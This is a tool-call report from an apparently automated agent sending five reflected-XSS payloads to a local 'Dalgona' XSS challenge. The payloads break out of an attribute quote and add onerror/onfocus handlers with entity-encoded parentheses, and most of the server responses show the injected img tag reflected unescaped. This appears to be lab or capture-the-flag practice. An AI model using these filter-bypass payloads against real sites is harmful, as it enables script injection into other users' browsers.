# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-5
- **Identifier**: quoted_onerror_payload_variant
- **Call ID**: 3KlUjxA9RCj2U3DSIv9eo1ApA9I

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32833
concurrent: 5
delay-seconds: 0
https: auto
max-body-size: 2048
method: GET
paths: |-
    /page?name=x%22%20onerror%3D%22alert%26%2340%3B%27XSS%27%26%2341%3B
    /page?name=x%22%20onerror%3D%22alert%26%2340%3BString.fromCharCode%26%2340%3B88%2C83%2C83%26%2341%3B%26%2341%3B
    /page?name=x%22%20onerror%3D%22alert%26%2340%3B%27XSS%27%26%2341%3B%22%20autofocus
    /page?name=x%22%20onfocus%3D%22alert%26%2340%3B%27XSS%27%26%2341%3B%22%20autofocus
    /page?name=x%22%20onerror%3D%22alert%26%2340%3B%27XSS%27%26%2341%3B%22%20x%3D%22y
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 5
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/5] /page?name=x%22%20onerror%3D%22alert%26%2340%3B%27XSS%27%26%2341%3B -> Status: 200, Size: 928 bytes
[info] [4/5] /page?name=x%22%20onfocus%3D%22alert%26%2340%3B%27XSS%27%26%2341%3B%22%20autofocus -> Status: 200, Size: 939 bytes
[info] [5/5] /page?name=x%22%20onerror%3D%22alert%26%2340%3B%27XSS%27%26%2341%3B%22%20x%3D%22y -> Status: 200, Size: 934 bytes
[info] [3/5] /page?name=x%22%20onerror%3D%22alert%26%2340%3B%27XSS%27%26%2341%3B%22%20autofocus -> Status: 200, Size: 939 bytes
[info] [2/5] /page?name=x%22%20onerror%3D%22alert%26%2340%3BString.fromCharCode%26%2340%3B88%2C83%2C83%26%2341%3B%26%2341%3B -> Status: 500, Size: 290 bytes
[info] === Batch Request Summary ===
[info] Total: 5, Success: 5, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-908296897.txt
[info] === Batch HTTP Request Results ===
Total Requests: 5
Successful: 5
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /page?name=x%22%20onerror%3D%22alert%26%2340%3B%27XSS%27%26%2341%3B
Status: 200
Size: 928 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 06:23:07 GMT
Content-Length: 928


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="x" onerror="alert&#40;'XSS'&#41;">
                </form>
            </div>
        </div>
    </html>


--- Request #4 ---
Path: /page?name=x%22%20onfocus%3D%22alert%26%2340%3B%27XSS%27%26%2341%3B%22%20autofocus
Status: 200
Size: 939 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 06:23:07 GMT
Content-Length: 939


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="x" onfocus="alert&#40;'XSS'&#41;" autofocus">
                </form>
            </div>
        </div>
    </html>


--- Request #5 ---
Path: /page?name=x%22%20onerror%3D%22alert%26%2340%3B%27XSS%27%26%2341%3B%22%20x%3D%22y
Status: 200
Size: 934 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 06:23:07 GMT
Content-Length: 934


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="x" onerror="alert&#40;'XSS'&#41;" x="y">
                </form>
            </div>
        </div>
    </html>


--- Request #3 ---
Path: /page?name=x%22%20onerror%3D%22alert%26%2340%3B%27XSS%27%26%2341%3B%22%20autofocus
Status: 200
Size: 939 bytes
HTTPS: false
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 06:23:07 GMT
Content-Length: 939


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="x" onerror="alert&#40;'XSS'&#41;" autofocus">
                </form>
            </div>
        </div>
    </html>


--- Request #2 ---
Path: /page?name=x%22%20onerror%3D%22alert%26%2340%3BString.fromCharCode%26%2340%3B88%2C83%2C83%26%2341%3B%26%2341%3B
Status: 500
Size: 290 bytes
HTTPS: false
Response:
HTTP/1.0 500 INTERNAL SERVER ERROR
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 06:23:07 GMT
Content-Length: 290

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /page?name=x%22%20onerror%3D%22alert%26%2340%...   200      928       
[info] 4      /page?name=x%22%20onfocus%3D%22alert%26%2340%...   200      939       
[info] 5      /page?name=x%22%20onerror%3D%22alert%26%2340%...   200      934       
[info] 3      /page?name=x%22%20onerror%3D%22alert%26%2340%...   200      939       
[info] 2      /page?name=x%22%20onerror%3D%22alert%26%2340%...   500      290       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
